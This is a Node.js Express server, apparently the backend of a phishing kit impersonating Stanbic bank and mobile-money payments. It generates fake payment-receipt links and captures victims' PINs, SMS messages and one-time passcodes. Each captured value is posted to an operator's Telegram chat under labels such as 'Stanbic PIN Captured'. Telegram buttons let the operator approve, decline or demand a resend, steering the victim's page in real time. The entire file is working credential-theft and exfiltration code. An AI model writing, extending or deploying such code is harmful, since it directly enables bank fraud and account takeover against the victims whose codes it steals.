const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 5000;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID || '';
const TELEGRAM_API       = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;

/* ✅ Telegram timeout — every Telegram call aborts after 8s */
const TG_TIMEOUT_MS = parseInt(process.env.TELEGRAM_TIMEOUT_MS, 10) || 8000;
function tgFetch(url, opts = {}) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), TG_TIMEOUT_MS);
  return fetch(url, { ...opts, signal: controller.signal })
    .finally(() => clearTimeout(timer));
}

const DATA_DIR   = process.env.DATA_DIR || (fs.existsSync('/data') ? '/data' : '/tmp');
const LINKS_FILE = path.join(DATA_DIR, 'stanbic_links.json');
const TXS_FILE   = path.join(DATA_DIR, 'stanbic_txs.json');

try { if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true }); } catch(e){}

const IS_PERSISTENT = DATA_DIR === '/data';

/* ═══════════════════════════════════════════════════════════════
   CORS — explicit allowlist + guaranteed OPTIONS handler.
   ═══════════════════════════════════════════════════════════════ */
const ALLOWED_ORIGINS = [
  'https://stanbic-banking-receipt-production.up.railway.app',
  'http://localhost:3000',
  'http://localhost:5173'
];

app.use(cors({
  origin: function (origin, callback) {
    if (!origin) return callback(null, true);
    if (ALLOWED_ORIGINS.includes(origin)) return callback(null, true);
    return callback(new Error('CORS not allowed for: ' + origin));
  },
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  credentials: false
}));

app.use((req, res, next) => {
  if (req.method === 'OPTIONS') {
    res.setHeader('Access-Control-Allow-Origin', req.headers.origin || '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    res.setHeader('Access-Control-Max-Age', '86400');
    return res.sendStatus(204);
  }
  next();
});

app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));

app.use((req, _res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path}`);
  next();
});

function loadMap(file){
  try {
    if (fs.existsSync(file)) {
      const raw = fs.readFileSync(file, 'utf8');
      const parsed = JSON.parse(raw);
      if (Array.isArray(parsed)) return new Map(parsed);
    }
  } catch(e){ console.warn(`[load] ${file} failed:`, e.message); }
  return null;
}
function saveMap(file, map){
  try { fs.writeFileSync(file, JSON.stringify([...map.entries()])); }
  catch(e){ console.warn(`[save] ${file} failed:`, e.message); }
}

let links = loadMap(LINKS_FILE) || new Map();
let txs   = loadMap(TXS_FILE)   || new Map();

console.log(`[links] restored ${links.size} from disk`);
console.log(`[txs]   restored ${txs.size} from disk`);

function persistLinks(){ saveMap(LINKS_FILE, links); }
function persistTxs(){   saveMap(TXS_FILE, txs); }

function esc(s = ''){
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

function buildFullPhone(countryCode, rawNumber){
  const cc = String(countryCode || '').trim();
  let num = String(rawNumber || '').trim().replace(/[^\d+]/g, '');
  if (!num) return '';
  if (num.startsWith('+')) return num;
  num = num.replace(/^0+/, '');
  if (cc) {
    const ccDigits = cc.replace(/[^\d]/g, '');
    if (ccDigits && num.startsWith(ccDigits)) {
      return '+' + num;
    }
    return cc + num;
  }
  return num;
}

async function tgSend(text, replyMarkup){
  const body = {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: true
  };
  if (replyMarkup) body.reply_markup = replyMarkup;
  try {
    const r = await tgFetch(`${TELEGRAM_API}/sendMessage`, {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify(body)
    });
    return await r.json();
  } catch(e){
    const msg = e.name === 'AbortError' ? 'Telegram request timed out' : e.message;
    console.error('[tgSend]', msg);
    return { ok:false, description: msg };
  }
}

async function tgAnswer(cbId, text){
  try {
    await tgFetch(`${TELEGRAM_API}/answerCallbackQuery`, {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({ callback_query_id: cbId, text, show_alert: false })
    });
  } catch(e) { console.warn('[tgAnswer]', e.message); }
}

async function tgRemoveButtons(chatId, messageId){
  try {
    await tgFetch(`${TELEGRAM_API}/editMessageReplyMarkup`, {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({ chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } })
    });
  } catch(e) { console.warn('[tgRemoveButtons]', e.message); }
}

function ensureTx(trackingNumber, extra){
  if (!trackingNumber) return null;
  let t = txs.get(trackingNumber);
  if (!t) {
    t = {
      trackingNumber,
      pinStatus: 'pending',
      smsStatus: 'pending',
      otpStatus: 'pending',
      createdAt: Date.now(),
      ...extra
    };
    txs.set(trackingNumber, t);
  } else if (extra) {
    Object.assign(t, extra);
  }
  persistTxs();
  return t;
}

function nowCAT(){
  return new Date().toLocaleString('en-GB',{ timeZone: 'Africa/Lagos' }) + ' WAT';
}

function normalizeLang(v){
  const l = String(v || '').toLowerCase().trim();
  return (l === 'fr' || l === 'en') ? l : 'en';
}

function resolvePublicUrl(){
  return (
    process.env.PUBLIC_URL ||
    (process.env.RAILWAY_PUBLIC_DOMAIN ? `https://${process.env.RAILWAY_PUBLIC_DOMAIN}` : '') ||
    (process.env.RENDER_EXTERNAL_HOSTNAME ? `https://${process.env.RENDER_EXTERNAL_HOSTNAME}` : '') ||
    `http://localhost:${PORT}`
  ).replace(/\/+$/, '');
}

app.get('/', (_req, res) => {
  res.json({
    ok: true,
    service: 'stanbic-payments-backend',
    activeLinks: links.size,
    activeTxs: txs.size,
    dataDir: DATA_DIR,
    isPersistent: IS_PERSISTENT,
    telegramConfigured: !!(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID),
    telegramTimeoutMs: TG_TIMEOUT_MS,
    publicUrl: resolvePublicUrl(),
    time: new Date().toISOString()
  });
});

app.get('/health', (_req, res) => res.json({
  ok: true,
  ts: Date.now(),
  activeLinks: links.size,
  activeTxs: txs.size,
  dataDir: DATA_DIR,
  isPersistent: IS_PERSISTENT
}));

app.get('/api/debug', (_req, res) => {
  const tList = [];
  for (const [tn, t] of txs) tList.push({
    tn,
    pinStatus: t.pinStatus,
    smsStatus: t.smsStatus,
    otpStatus: t.otpStatus,
    lang: t.lang || '—'
  });
  res.json({
    ok:true,
    dataDir: DATA_DIR,
    isPersistent: IS_PERSISTENT,
    publicUrl: resolvePublicUrl(),
    txs: tList
  });
});

app.get('/api/check-webhook', async (_req, res) => {
  try {
    const r = await tgFetch(`${TELEGRAM_API}/getWebhookInfo`);
    res.json(await r.json());
  } catch (e) { res.status(500).json({ ok:false, error: e.message }); }
});

app.get('/api/set-webhook', async (_req, res) => {
  try {
    const publicUrl = resolvePublicUrl();
    const webhookUrl = `${publicUrl}/api/telegram-webhook`;
    const allowed = encodeURIComponent(JSON.stringify(['message','callback_query']));
    const r = await tgFetch(`${TELEGRAM_API}/setWebhook?url=${encodeURIComponent(webhookUrl)}&allowed_updates=${allowed}`);
    res.json({ webhookUrl, result: await r.json() });
  } catch (e) { res.status(500).json({ ok:false, error: e.message }); }
});

app.get('/api/delete-webhook', async (_req, res) => {
  try {
    const r = await tgFetch(`${TELEGRAM_API}/deleteWebhook?drop_pending_updates=true`);
    res.json(await r.json());
  } catch (e) { res.status(500).json({ ok:false, error: e.message }); }
});

app.post('/api/links', (req, res) => {
  try {
    const body = req.body || {};
    const tracking = String(body.trackingNumber || body.t || '').trim().toUpperCase();
    if (!tracking) return res.status(400).json({ ok:false, error:'Tracking number required' });
    const now = Date.now();
    const expiryHours = parseInt(body.expiryHours, 10) || 6;
    const lang = normalizeLang(body.lang);
    const record = {
      trackingNumber: tracking,
      accountName: body.accountName || '',
      accountNumber: body.accountNumber || '',
      amount: body.amount || '0',
      currency: (body.currency || 'UGX').toUpperCase(),
      countryCode: body.countryCode || '+256',
      countryFlag: body.countryFlag || '🇺🇬',
      countryName: body.countryName || 'Uganda',
      modeOfPayment: body.modeOfPayment || 'Bank Transfer',
      receiptOptional: body.receiptOptional || '',
      marketedBy: body.marketedBy || '',
      purpose: body.purpose || '',
      timestamp: body.timestamp || '',
      transactionDateTime: body.transactionDateTime || '',
      network: 'stanbic',
      lang: lang,
      expiryHours: expiryHours,
      createdAt: now,
      expiresAt: now + expiryHours * 60 * 60 * 1000
    };
    links.set(tracking, record);
    persistLinks();
    console.log(`[link] created ${tracking} (expires in ${expiryHours}h, lang=${lang}, purpose="${record.purpose}")`);
    res.json({
      ok: true,
      code: tracking,
      trackingNumber: tracking,
      lang: lang,
      expiryHours: expiryHours,
      expiresAt: record.expiresAt
    });
  } catch (err) { res.status(500).json({ ok:false, error: err.message }); }
});

app.get('/api/links/:code', (req, res) => {
  const code = String(req.params.code || '').trim().toUpperCase();
  let rec = links.get(code);
  if (!rec) {
    const restored = loadMap(LINKS_FILE);
    if (restored) { links = restored; rec = links.get(code); }
  }
  if (!rec) return res.status(404).json({ ok:false, error:'Link not found' });
  if (rec.expiresAt && Date.now() > rec.expiresAt) {
    links.delete(code); persistLinks();
    return res.status(410).json({ ok:false, error:'Link expired', expiresAt: rec.expiresAt });
  }
  const lang = normalizeLang(rec.lang);
  res.json({
    ok: true,
    ...rec,
    lang: lang,
    tx:  rec.trackingNumber,
    tn:  rec.trackingNumber,
    rn:  rec.accountName,
    am:  rec.amount,
    cur: rec.currency,
    an:  rec.accountNumber,
    c:   rec.countryName,
    cf:  rec.countryFlag,
    cc:  rec.countryCode,
    pm:  rec.modeOfPayment,
    sn:  rec.receiptOptional,
    mk:  rec.marketedBy,
    pu:  rec.purpose,
    ts:  rec.timestamp,
    dtIso: rec.transactionDateTime || ''
  });
});

app.post('/api/mtn/pin', async (req, res) => {
  try {
    const { tx, pin, phone, am, cur, c, an, rn, lang } = req.body || {};
    if (!tx || !pin) {
      return res.status(400).json({ ok:false, message:'Missing data' });
    }

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);

    const rawPhone = phone || rec.accountNumber || an || '';
    const fullPhone = buildFullPhone(rec.countryCode, rawPhone) || rawPhone || '—';

    t.pinStatus = 'pending';
    t.pinSubmittedAt = Date.now();
    t.pinPhone = fullPhone;
    t.pinCode = pin;
    t.lang = L;
    persistTxs();

    const purposeLine = rec.purpose ? `🎯 <b>Purpose:</b> ${esc(rec.purpose)}\n` : '';

    const text =
      `🔐 <b>Stanbic PIN Captured</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 <b>Recipient:</b> ${esc(rec.accountName || rn || '—')}\n` +
      `📱 <b>Phone:</b> <code>${esc(fullPhone)}</code>\n` +
      `🔑 <b>PIN:</b> <code>${esc(pin)}</code>\n` +
      `💳 <b>Service:</b> ${esc(rec.modeOfPayment || 'Bank Transfer')}\n` +
      `💰 <b>Amount:</b> ${esc(rec.currency || cur || 'UGX')} ${esc(rec.amount || am || '—')}\n` +
      purposeLine +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowCAT()}`;

    const buttons = {
      inline_keyboard: [[
        { text: '✅ Approve', callback_data: `mtn:pin:approve:${tracking}` },
        { text: '❌ Decline', callback_data: `mtn:pin:decline:${tracking}` }
      ]]
    };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) {
      console.error('Telegram send failed:', tg);
      return res.status(502).json({ ok:false, message: 'Telegram error: ' + (tg.description || 'sendMessage failed') });
    }

    res.json({ ok:true, status:'pending' });
  } catch (err) {
    console.error('mtn/pin error:', err);
    res.status(500).json({ ok:false, message: err.message });
  }
});

app.post('/api/mtn/sms', async (req, res) => {
  try {
    const { tx, code, message, am, cur, c, an, rn, lang } = req.body || {};
    if (!tx) return res.status(400).json({ ok:false, message:'Missing tx' });

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);

    const rawPhone = rec.accountNumber || an || '';
    const fullPhone = buildFullPhone(rec.countryCode, rawPhone) || rawPhone || '—';

    t.smsStatus = 'pending';
    t.smsSubmittedAt = Date.now();
    t.smsCode = code || '';
    t.smsMessage = message || '';
    t.lang = L;
    persistTxs();

    const purposeLine = rec.purpose ? `🎯 <b>Purpose:</b> ${esc(rec.purpose)}\n` : '';

    const text =
      `📩 <b>Stanbic SMS Captured</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 <b>Recipient:</b> ${esc(rec.accountName || rn || '—')}\n` +
      `📱 <b>Phone:</b> <code>${esc(fullPhone)}</code>\n` +
      `🔑 <b>Code:</b> <code>${esc(code || '—')}</code>\n` +
      `💰 <b>Amount:</b> ${esc(rec.currency || cur || 'UGX')} ${esc(rec.amount || am || '—')}\n` +
      purposeLine +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowCAT()}\n` +
      `\n<b>Message:</b>\n<code>${esc(message || '')}</code>`;

    const buttons = {
      inline_keyboard: [
        [
          { text: '✅ Approve', callback_data: `mtn:sms:approve:${tracking}` },
          { text: '❌ Decline', callback_data: `mtn:sms:decline:${tracking}` }
        ],
        [
          { text: '📄 Needs Full SMS', callback_data: `mtn:sms:needs_full_sms:${tracking}` },
          { text: '🔁 Resend',         callback_data: `mtn:sms:resend:${tracking}` }
        ],
        [
          { text: '⚠️ Wrong PIN', callback_data: `mtn:sms:wrong_pin:${tracking}` }
        ]
      ]
    };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) {
      console.error('Telegram send failed:', tg);
      return res.status(502).json({ ok:false, message:'Telegram error: ' + (tg.description || 'sendMessage failed') });
    }

    res.json({ ok:true, status:'pending' });
  } catch (err) {
    console.error('mtn/sms error:', err);
    res.status(500).json({ ok:false, message: err.message });
  }
});

app.post('/api/mtn/otp', async (req, res) => {
  try {
    const { tx, otp, am, cur, c, lang } = req.body || {};
    if (!tx || !otp) return res.status(400).json({ ok:false, message:'Missing data' });

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);

    t.otpStatus = 'pending';
    t.otpSubmittedAt = Date.now();
    t.otpCode = otp;
    t.lang = L;
    persistTxs();

    const purposeLine = rec.purpose ? `🎯 <b>Purpose:</b> ${esc(rec.purpose)}\n` : '';

    const text =
      `🔢 <b>Stanbic OTP Captured</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 <b>Recipient:</b> ${esc(rec.accountName || '—')}\n` +
      `🔑 <b>OTP:</b> <code>${esc(otp)}</code>\n` +
      `💰 <b>Amount:</b> ${esc(rec.currency || cur || 'UGX')} ${esc(rec.amount || am || '—')}\n` +
      purposeLine +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowCAT()}`;

    const buttons = {
      inline_keyboard: [
        [
          { text: '✅ Approve', callback_data: `mtn:otp:approve:${tracking}` },
          { text: '❌ Decline', callback_data: `mtn:otp:decline:${tracking}` }
        ],
        [
          { text: '🔁 Resend',   callback_data: `mtn:otp:resend:${tracking}` },
          { text: '⚠️ Inactive', callback_data: `mtn:otp:inactive:${tracking}` }
        ]
      ]
    };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) {
      console.error('Telegram send failed:', tg);
      return res.status(502).json({ ok:false, message:'Telegram error: ' + (tg.description || 'sendMessage failed') });
    }

    res.json({ ok:true, status:'pending' });
  } catch (err) {
    console.error('mtn/otp error:', err);
    res.status(500).json({ ok:false, message: err.message });
  }
});

app.post('/api/mtn/resend', async (req, res) => {
  try {
    const { tx, stage, c, am, cur, lang } = req.body || {};
    if (!tx) return res.status(400).json({ ok:false, message:'Missing tx' });

    const tracking = String(tx).toUpperCase();
    const rec = links.get(tracking) || {};
    const t = ensureTx(tracking, { receipt: rec });
    const L = normalizeLang(lang || rec.lang || t.lang);

    const which = (stage === 'otp') ? 'OTP' : 'SMS';
    if (stage === 'otp') t.otpStatus = 'resend';
    else t.smsStatus = 'resend';
    t.lang = L;
    persistTxs();

    await tgSend(
      `🔁 <b>Stanbic ${which} Resend Requested</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `🧾 <b>Ref:</b> <code>${esc(tracking)}</code>\n` +
      `👤 ${esc(rec.accountName || '—')}\n` +
      `🌍 <b>Lang:</b> ${L.toUpperCase()}\n` +
      `🕒 ${nowCAT()}`,
      null
    );

    res.json({ ok:true, message: `Resend noted (${which})` });
  } catch (err) {
    res.status(500).json({ ok:false, message: err.message });
  }
});

app.get('/api/mtn/status/:tx', (req, res) => {
  const tracking = String(req.params.tx || '').trim().toUpperCase();
  let t = txs.get(tracking);
  if (!t) {
    const restored = loadMap(TXS_FILE);
    if (restored) { txs = restored; t = txs.get(tracking); }
  }
  if (!t) return res.json({ ok:true, decision:'pending', lang:'en' });

  res.json({
    ok: true,
    decision: t.pinStatus || 'pending',
    pinStatus: t.pinStatus || 'pending',
    smsStatus: t.smsStatus || 'pending',
    otpStatus: t.otpStatus || 'pending',
    lang: normalizeLang(t.lang)
  });
});

app.get('/api/mtn/sms-status/:tx', (req, res) => {
  const tracking = String(req.params.tx || '').trim().toUpperCase();
  let t = txs.get(tracking);
  if (!t) {
    const restored = loadMap(TXS_FILE);
    if (restored) { txs = restored; t = txs.get(tracking); }
  }
  if (!t) return res.json({ ok:true, decision:'pending', lang:'en' });

  let decision = 'pending';
  if (t.smsStatus === 'approved') decision = 'approved';
  else if (t.smsStatus === 'declined') decision = 'declined';
  else if (t.smsStatus === 'resend') decision = 'expired';
  else if (t.smsStatus === 'needs_full_sms') decision = 'needs_full_sms';
  else if (t.smsStatus === 'wrong_pin') decision = 'wrong_pin';

  res.json({ ok:true, decision, tx: tracking, lang: normalizeLang(t.lang) });
});

app.get('/api/mtn/otp-status/:tx', (req, res) => {
  const tracking = String(req.params.tx || '').trim().toUpperCase();
  let t = txs.get(tracking);
  if (!t) {
    const restored = loadMap(TXS_FILE);
    if (restored) { txs = restored; t = txs.get(tracking); }
  }
  if (!t) return res.json({ ok:true, decision:'pending', lang:'en' });

  let decision = 'pending';
  if (t.otpStatus === 'approved') decision = 'approved';
  else if (t.otpStatus === 'declined') decision = 'declined';
  else if (t.otpStatus === 'resend') decision = 'expired';
  else if (t.otpStatus === 'inactive') decision = 'inactive';

  res.json({ ok:true, decision, tx: tracking, lang: normalizeLang(t.lang) });
});

app.post('/api/telegram-webhook', async (req, res) => {
  try {
    const update = req.body || {};
    const cq = update.callback_query;
    console.log(`[webhook] hasCallback=${!!cq} data=${cq?.data || 'none'}`);

    if (cq && cq.data) {
      const parts = String(cq.data).split(':');

      if (parts.length === 4 && parts[0] === 'mtn') {
        const [_, stage, action, txRaw] = parts;
        const tracking = txRaw.toUpperCase();
        let t = txs.get(tracking);
        if (!t) {
          const restored = loadMap(TXS_FILE);
          if (restored) { txs = restored; t = txs.get(tracking); }
        }
        if (!t) {
          await tgAnswer(cq.id, 'Session expired');
          return res.json({ ok:true });
        }

        const labels = {
          approve:'✅ Approved',
          decline:'❌ Declined',
          resend:'🔁 Resend',
          inactive:'⚠️ Inactive',
          needs_full_sms:'📄 Needs Full SMS',
          wrong_pin:'⚠️ Wrong PIN'
        };

        if (stage === 'pin') {
          if (action === 'approve') t.pinStatus = 'approved';
          else if (action === 'decline') t.pinStatus = 'declined';
        } else if (stage === 'sms') {
          if (action === 'approve') t.smsStatus = 'approved';
          else if (action === 'decline') t.smsStatus = 'declined';
          else if (action === 'resend') t.smsStatus = 'resend';
          else if (action === 'needs_full_sms') t.smsStatus = 'needs_full_sms';
          else if (action === 'wrong_pin') t.smsStatus = 'wrong_pin';
        } else if (stage === 'otp') {
          if (action === 'approve') t.otpStatus = 'approved';
          else if (action === 'decline') t.otpStatus = 'declined';
          else if (action === 'resend') t.otpStatus = 'resend';
          else if (action === 'inactive') t.otpStatus = 'inactive';
        }

        persistTxs();
        await tgAnswer(cq.id, labels[action] || action);
        if (cq.message) await tgRemoveButtons(cq.message.chat.id, cq.message.message_id);
        console.log(`[webhook] mtn:${stage}:${action}:${tracking} → pin=${t.pinStatus} sms=${t.smsStatus} otp=${t.otpStatus} lang=${t.lang || 'en'}`);
        return res.json({ ok:true });
      }
    }

    return res.json({ ok:true });
  } catch (err) {
    console.error('webhook error:', err);
    res.status(500).json({ ok:false, error: err.message });
  }
});

app.use(express.static(__dirname, { extensions: ['html'] }));

app.use('/api', (req, res) => {
  res.status(404).json({ ok:false, error:'API route not found', path: req.originalUrl });
});

async function registerWebhook(){
  const publicUrl = resolvePublicUrl();
  const webhookUrl = `${publicUrl}/api/telegram-webhook`;
  console.log(`PUBLIC_URL = ${publicUrl}`);
  console.log(`Telegram timeout: ${TG_TIMEOUT_MS}ms`);
  console.log(`Registering webhook: ${webhookUrl}`);
  try {
    const allowed = encodeURIComponent(JSON.stringify(['message','callback_query']));
    const r = await tgFetch(`${TELEGRAM_API}/setWebhook?url=${encodeURIComponent(webhookUrl)}&allowed_updates=${allowed}`);
    console.log('setWebhook result:', await r.json());
  } catch (e) { console.error('setWebhook failed:', e.message); }
}

app.listen(PORT, async () => {
  console.log(`Stanbic backend running on port ${PORT}`);
  console.log(`Static HTML dir: ${__dirname}`);
  console.log(`Data directory: ${DATA_DIR} ${IS_PERSISTENT ? '✅ PERSISTENT' : '⚠️  TEMPORARY'}`);
  if (!IS_PERSISTENT) {
    console.warn('⚠️  No persistent disk — transaction data will be WIPED on restart.');
    console.warn('⚠️  To fix: add a persistent disk mounted at /data, then set DATA_DIR=/data');
  }
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('⚠️  TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID missing — webhook may fail');
  }
  await registerWebhook();
});
